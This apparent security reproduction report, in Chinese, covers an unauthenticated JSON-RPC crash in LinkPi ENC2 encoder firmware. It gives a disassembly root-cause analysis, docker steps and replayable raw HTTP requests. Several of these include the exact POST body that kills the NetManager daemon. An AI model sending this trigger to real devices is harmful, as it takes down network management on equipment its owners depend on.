# VULN-jsonrpc-null-deref-dos —— LinkPi ENC2 20260930 nginx `/RPC*` 反代未认证空指针解引用（libLinkBase `JsonRPCServer::call` 未知对象名 → SIGSEGV，NetManager 崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`）
- 发现来源：本轮自审（vendor 公共库 `libLinkBase.so.1.0.0` 的 `JsonRPCServer::call`
  + nginx `web.conf` 的 `/RPC*` 反代规则）
- 漏洞组件：`/usr/lib/libLinkBase.so.1.0.0` 的 `JsonRPCServer::call(QString, QList<QVariant>)`
  （ENC2 该库内符号地址 0x2ff30，长度 0xbb8；sha256
  `9e1ed1d7c7d59cbe6ec024f5a100c6b658d2aab096626c447ac697a5f5ca136d`）。
  该库被 ENC2 的 7 个 vendor RPC daemon 依赖（`objdump -p` 的 NEEDED：
  `NetManager`、`PortCtrl`、`Encoder`、`mqtt`、`PTZ`、`OLED`、`Logger`；ENC2 固件不含 ENC1 的
  `/link/bin/Monitor`）。本轮以 `/link/bin/NetManager` 实测。
- 暴露面：nginx `web.conf` 把 `/RPC*` 无条件反代到各 daemon（无认证、无 header 校验）：
  `/RPC`→6001 Encoder、`/RPC2`→6002 NetManager、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、
  `/RPC5`→7010 PTZ、`/RPC6`→7020（ENC2 无对应二进制）、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger。
  本轮 PoC 走 `/RPC2` → `127.0.0.1:6002` → `/link/bin/NetManager`（Qt JSON-RPC daemon，
  注册 object `net`）。
- 根因（反汇编 ENC2 `libLinkBase.so.1.0.0`，`JsonRPCServer::call` 0x2ff30–0x30ae8）：
  1. 0x30074 调 `QString::split` 把 method 拆成 `object.function` 两段；
  2. 0x3013c 调 `QMapData<QString,QObject*>::findNode` 在 `this+0x10` 的 object map
     里查 object 名；0x30140 `cmp r0,#0`；命中时 0x30144 `ldrne r3,[r0,#0x10]`、
     0x30148 `strne r3,[sp,#0x94]`；未命中 0x3014c `beq 0x308d0`；
  3. 未命中分支 0x308d0…：0x3096c 调 `QMapDataBase::createNode` 为未知 object 名插入新节点，
     其 value 是 **NULL QObject\***：0x309b8 `movne r3,#0`、0x309bc `strne r3,[r5,#0x10]`、
     0x309c0 `strne r3,[sp,#0x94]`，然后 0x309cc `b 0x30150`；
  4. 0x30150 `ldr r0,[sp,#0x94]`（= NULL）→ 0x30154 `ldr r3,[r0]` → **空指针解引用
     → SIGSEGV**（0x30158 `ldr r3,[r3]` / 0x3015c `blx r3` 走不到）。
  正常路径在 object 找到时把 `[r0,#0x10]`（QObject*）放进 `[sp,#0x94]`（0x30144/0x30148），
  所以只有「object 名未知」才会走到 NULL。function 名未知（object 已知）不会崩：
  日志只记 `call func "..." failed` 并返回 `{"result": null}`（对照见 §6）。
- 触发（经 nginx 80 端口、未认证）：
  `POST /RPC2` JSON-RPC `{"id":1,"jsonrpc":"2.0","method":"rpcz_<hex>.no_such_method","params":[]}`
  —— 任一未登记的 object 前缀（本轮实测 `rpcz_6dd8cac4.no_such_method`）都会使
  `/link/bin/NetManager` 进程立即 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
  退出（容器 `/tmp/netmgr.log`）。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`（Web UI 有 `session.php` 会话门）
  - 对照 2：`POST /RPC2` `net.no_such_fn` → 200 `{"id":1,"jsonrpc":"2.0","result":null}`
    （已知 object、未知 function：daemon 存活，日志 `call func "no_such_fn" failed`）
  - 触发：`POST /RPC2` `rpcz_6dd8cac4.no_such_method` → HTTP **502 Bad Gateway**
  - 复查：再次 `POST /RPC2` `net.no_such_fn` → 仍 502（daemon 已死，不自动恢复）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302 `/login.php`（nginx/php-fpm 不受影响）
  - 容器日志 `/tmp/netmgr.log` 尾部：`call func "no_such_fn" failed` /
    `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` / `Segmentation fault`
- 证据：`evidence/VULN-jsonrpc-null-deref-dos.pcap`（66 帧，见 §5）、
  `poc/VULN-jsonrpc-null-deref-dos.py`、本报告
- 估计严重度：CWE-476（NULL Pointer Dereference）→ 未认证远端 daemon 崩溃（DoS），
  CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**（见 §2 关于重启逻辑的边界说明）

## 2. 前置条件与边界

- 前置条件：
  - **目标 daemon 必须处于运行状态**。真实固件启动链无条件拉起各 daemon：
    `/link/shell/init.sh` 第 14 行 `/link/bin/Logger &`、第 16 行 `/link/bin/NetManager &`，
    第 20 行 `/link/shell/app.sh start &`；`app.sh` 的 `default_programs` 含
    php/nginx/NetManager/OLED/PTZ/PortCtrl/mqtt 等，`start_monitor()` 每 `sleep 3` 检查一次
    并把缺失的程序重新拉起（`init_monitor_list` 只把 `/link/bin` 下实际存在的程序写进
    `/tmp/app.monitor.list`；ENC2 没有 `/link/bin/Monitor`，该行不会出现）。
    即出厂设备默认运行这些 daemon。
  - 本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx，见 `REPORT-CVE-2026-155911.md` §3）
    没有自动拉起任何 daemon，因此在实验容器内按固件启动方式手工启动 NetManager
    （不改镜像、不加特权、不发布新端口）：
    ```bash
    docker exec -d linkpi_enc2_20260930 sh -c \
      'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
    ```
    之后 nginx 的 `/RPC2`（80 端口）即把请求反代到 `127.0.0.1:6002`。
- 不需要的条件：无需会话、无需 Digest、无需任何 header/凭据；不需要设备重启。
- 边界（如实记录，影响定级）：
  - **真实设备上 `app.sh` 的 `start_monitor` 循环每 3 秒会拉起被杀掉的 NetManager**
    （`/tmp/app.monitor.list` 含 `/link/bin/NetManager`）。所以单次请求造成的是
    「进程崩溃 + 约 3 秒以上的 RPC 不可用窗口」（期间所有在飞的 RPC/网络管理调用失败），
    持续 DoS 需要攻击者反复发请求（每 ≤3 秒一次即可维持，无需额外权限/状态，
    符合 CVSS AC:L 的「sustained while the attacker continues to deliver the attack」）。
    实验容器 `entry.sh` 未运行 `app.sh`，所以本次实测中 NetManager 保持死亡（502 持续）。
  - 每个 daemon 都链接同一个 `libLinkBase` 并注册 `JsonRPCServer`（`objdump -p` 复核，见 §1），
    但本轮**只实测了 NetManager（/RPC2）**；其余 6 个 daemon（Encoder 容器内起不来，
    Logger/mqtt/PTZ/OLED 等本轮测试中不稳定或未逐个做崩溃实测）未逐个形成 PASS 证据，
    仅从公共库层面记录为同一根因的受影响面。
  - ENC2 没有 `/link/bin/Monitor`：`/RPC6`（7020）在 ENC2 无后端（与 ENC1 的差异）。
  - 该 NULL 解引用是进程级崩溃；不会造成持久化破坏（map 里的 NULL 节点随进程死亡消失），
    也不是 RCE（未发现配合的利用路径）。
  - 未测：真实设备（非容器）上 `start_monitor` 重启窗口的实际可观测性。

## 3. 复现环境

- 固件/镜像（ENC2 20260930）：
  - 固件 zip sha256 `cf6a085a4e20d24c71d0e7503679e89387117c6ca2ec0040d9f825809aae9f59`；
    `rootfs.img` sha256 `b4e64cde528e01891c0be4c4f639727f4610abb23de42ae279295dc585e8e146`
  - 镜像 `linkpi-enc2:20260930`，digest
    `sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57233）；
    nginx/1.22.1、PHP/8.0.28
- ENC2 的 `libLinkBase` 与 ENC1 不同（sha256 `9e1ed1d7…` vs `5768db33…`），本文引用的偏移
  均取自 ENC2 固件的 `libLinkBase.so.1.0.0`。
- 本轮改动：**仅实验容器内**启动 vendor `/link/bin/NetManager`（见 §2），镜像未改；
  容器内除 `/tmp/netmgr.log` 外无其它落盘改动。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2_20260930 linkpi-enc2:20260930
PORT=$(docker port linkpi_enc2_20260930 80/tcp | sed 's/.*://')
# 按固件 init.sh 第 16 行的方式启动 vendor NetManager（镜像 entry.sh 不启动它）
docker exec -d linkpi_enc2_20260930 sh -c \
  'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<unknown object>` 名；5 个请求全部带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `POST /RPC2` `net.no_such_fn`（有界重试至 daemon 就绪） | 200 `{"id":1,"jsonrpc":"2.0","result":null}` |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `POST /RPC2` `rpcz_<8hex>.no_such_method` | 502 Bad Gateway（daemon SIGSEGV） |
| 4 | `POST /RPC2` `net.no_such_fn` | 502（仍死，不自动恢复） |
| 5 | `GET /dashboard.php` | 302 `/login.php`（web 层不受影响） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：`POST /RPC2`（NetManager，libLinkBase JsonRPCServer）已注册对象 + 未知函数 `net.no_such_fn` → HTTP 200 `{"result": null}`（daemon 存活，分发正常）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 69
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5ccb2345633a1351a53615cc
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_fn", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 2 步：对照：`GET /dashboard.php` → 302（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5ccb2345633a1351a53615cc
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b749168bb6356ed25290334bf5bfd6b9; path=/
Location: /login.php
```

### 第 3 步：触发：`POST /RPC2` 方法名的对象前缀是未注册对象 → `{rpcz_<hex>.no_such_method}` → 502（`/link/bin/NetManager` 段错误崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5ccb2345633a1351a53615cc
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_6dd8cac4.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 4 步：验证：再发基线的 `net.no_such_fn` → 仍 502（daemon 没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 69
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-5ccb2345633a1351a53615cc
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_fn", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-5ccb2345633a1351a53615cc
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=6f0e6243791689a925a2cf46e9f77d10; path=/
Location: /login.php
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-jsonrpc-null-deref-dos.pcap`：**66 帧**；sha256 `eddd0f0bc0a7649d71e2c98a18f70d89620724c3161c8e4c00cc83a147efd691`
- nonce：`RV-5ccb2345633a1351a53615cc`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **5** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57233`（宿主发布端口）
- 逐帧（`tshark` 复核；5 个 HTTP 请求、5 条 TCP 会话、共 66 帧）：
  - 帧 6 `POST /RPC2` → 帧 9（`200`）
  - 帧 19 `GET /dashboard.php` → 帧 21（`302`）
  - 帧 32 `POST /RPC2` → 帧 35（`502`）
  - 帧 46 `POST /RPC2` → 帧 49（`502`）
  - 帧 59 `GET /dashboard.php` → 帧 61（`302`）


### 5.2 关键响应 / 日志

- 基线 `net.no_such_fn` 响应体：`{"id": 1, "jsonrpc": "2.0", "result": null}`
- 触发请求响应：HTTP 502 `502 Bad Gateway`（nginx 无法连上已崩溃的 `127.0.0.1:6002`）
- 触发后复查：HTTP 502（持续）
- 容器内 `/tmp/netmgr.log` 尾部（同一镜像容器复跑，pid/时间每次不同）：
  `call func "no_such_fn" failed` /
  `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` / `Segmentation fault`
- 触发后容器内进程表里已无 NetManager 进程（qemu-arm-static 子进程只剩 web 层与守护进程）

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 触发前 `POST /RPC2 net.no_such_fn`（未认证） | 200，`result:null`（daemon 存活） | 200 |
| 对照 2 | 触发前 `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 触发 | `POST /RPC2` 未知 object 的 method | 502，daemon 崩溃 | 502；`signal 11` |
| 复查 | 再次 `POST /RPC2 net.no_such_fn` | 502（不自动恢复） | 502 |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 未出条目的候选 / 边界记录

- nginx 80 端口 RPC 反代映射（`web.conf`）：`/RPC`→6001、`/RPC2`→6002、`/RPC3`→6003、
  `/RPC4`→6004、`/RPC5`→7010、`/RPC6`→7020（ENC2 无 Monitor 二进制，无后端）、
  `/RPC7`→7030、`/RPC8`→7040、`/RPC9`→7050（无对应 vendor 二进制）。
- 其余 6 个 daemon（Encoder/PortCtrl/mqtt/PTZ/OLED/Logger）容器内起不来或不稳定，本轮未逐个做
  「未知 object → 崩溃」实测，仅从公共库 `libLinkBase` 层面记录为同一根因的受影响面
  （未形成 PASS 证据）。
- `/socket.io`（7857）、`/logger.io`（7859）、`/webrtc`（8081）在容器内无监听。
- 真实设备上 `app.sh start_monitor` 每 3 秒会把被杀的 NetManager 拉回来，持续 DoS 需每 ≤3 秒重发；
  容器内 `entry.sh` 未跑 `app.sh`，实测保持 502。

## 8. 参考

- 固件 `/usr/lib/libLinkBase.so.1.0.0`（ENC2，sha256
  `9e1ed1d7c7d59cbe6ec024f5a100c6b658d2aab096626c447ac697a5f5ca136d`）：
  `JsonRPCServer::call` 0x2ff30、`QMapData<QString,QObject*>::findNode` 调用 0x3013c、
  未命中分支 0x308d0–0x309cc（`createNode` 0x3096c；NULL 写入 0x309b8/0x309bc/0x309c0）、
  NULL 解引用 0x30150–0x3015c
- 固件 `/link/bin/NetManager`（`/RPC2` → 6002，object `net`）
- `/usr/nginx/conf/web.conf`（`location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }`）
- `/link/shell/init.sh` 第 14/16/20 行；`/link/shell/app.sh` 的 `default_programs`、
  `start_monitor()`、`init_monitor_list()`
- `REPORT-CVE-2026-155911.md`（镜像/固件环境）、
  `REPORT-VULN-netmanager-rpc-cmd-injection.md`
